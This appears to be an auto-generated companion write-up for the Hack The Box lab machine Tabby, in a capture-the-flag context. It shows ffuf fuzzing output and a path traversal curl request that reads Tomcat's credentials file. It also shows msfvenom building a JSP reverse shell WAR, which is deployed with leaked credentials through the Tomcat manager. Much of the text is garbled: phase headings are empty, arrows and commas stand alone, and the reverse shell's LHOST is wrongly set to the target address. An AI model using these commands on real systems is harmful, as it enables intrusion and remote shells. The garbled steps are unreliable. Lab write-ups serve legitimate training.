# Tabby - Write-up

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-1D71C852255E648B`
> Repository: Hackplayers/hackthebox-writeups
> Original path: machines/Tabby/tabby-HTB-WU-noraj.pdf
> Source: https://github.com/Hackplayers/hackthebox-writeups/blob/6c1bba2965dc180fdb7d2287ff8e48780c565aa4/machines/Tabby/tabby-HTB-WU-noraj.pdf
> License: GPL
> Validation: unverified
> Verification: imported
> Category: miscellaneous

**Category:** `miscellaneous`
**Subcategory:** `encoding`
**Platform:** Unknown
**Difficulty:** 

## Description

Public write-up for Tabby - Write-up.

## Concept

Reproduce the documented solution for Tabby - Write-up and recover the flag.

## Objective

Reproduce the documented solution for Tabby - Write-up and recover the flag.

## Validation Notes

Extracted from a public write-up; not independently reproduced or executed in a challenge environment.

## Indicators

- :
- .
- Let’s craft a WAR reverse shell.

## Tools

nmap, ffuf, curl, wget, python, file, tcpdump, git

## Phases

### analysis: :

, → , → → , , →

**Expected:** $ ffuf -u http://{target_ip}/FUZZ -r -c -w
~/CTF/tools/SecLists/Discovery/Web-Content/raft-small-words-lowercase.txt -e
...
.txt,.html,.php -fc 403
...
/'___\ /'___\
/'___\
/\ \__/ /\ \__/ __ __ /\ \__/
\ \ ,__\\ \ ,__\/\ \/\ \ \ \ ,__\
\ \ \_/ \ \ \_/\ \ \_\ \ \ \ \_/
\ \_\
\ \_\ \ \____/ \ \_\
\/_/
\/_/
\/___/
\/_/
...
v1.2.0-git
________________________________________________
...
:: Method
: GET
:: URL
: http://{target_ip}/FUZZ
:: Wordlist
: FUZZ:
/home/noraj/CTF/tools/SecLists/Discovery/Web-Content/raft-small-words-lowercase.txt
...
:: Extensions
: .txt .html .php
:: Follow redirects : true
:: Calibration
: false
:: Timeout
: 10
:: Threads
: 40
:: Matcher
: Response status: 200,204,301,302,307,401,403
:: Filter
: Response status: 403
________________________________________________
...
index.php
[Status: 200, Size: 14175, Words: 2135, Lines: 374]
news.php
[Status: 200, Size: 0, Words: 1, Lines: 1]
.
[Status: 200, Size: 14175, Words: 2135, Lines: 374]
:: Progress: [153068/153068] :: Job [1/1] :: 773 req/sec :: Duration: [0:03:18] :: Errors: 0
::

### analysis: .

→ , → ,

**Expected:** $ curl
'http://megahosting.htb/news.php?file=../../../../../../../usr/share/tomcat9/etc/tomcat-
...
users.xml'
...
version="1.0" encoding="UTF-8"

xmlns=
"http://tomcat.apache.org/xml"

<!--
: By default, no user is included in the "manager-gui" role required
NOTE
to operate

### exploitation: Let’s craft a WAR reverse shell.

→ , → , → ,

**Expected:** $ msfvenom --list payloads | grep -i jsp
java/jsp_shell_bind_tcp
Listen for a connection and spawn a
command shell
...
java/jsp_shell_reverse_tcp
Connect back to attacker and spawn a
command shell
...
$ msfvenom -p java/jsp_shell_reverse_tcp LHOST={target_ip} LPORT=9999 -f war > revshell.war
...
$ curl -X PUT -u 'tomcat':'$3cureP4s5w0rd123!' -T revshell.war
'http://tabby.htb:8080/manager/text/deploy?path=/noraj'
...
OK - Deployed application at context path [/noraj]

## Source

- Repository: `Hackplayers/hackthebox-writeups`
- Path: `machines/Tabby/tabby-HTB-WU-noraj.pdf`
- Commit: `6c1bba2965dc180fdb7d2287ff8e48780c565aa4`
- URL: https://github.com/Hackplayers/hackthebox-writeups/blob/6c1bba2965dc180fdb7d2287ff8e48780c565aa4/machines/Tabby/tabby-HTB-WU-noraj.pdf

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
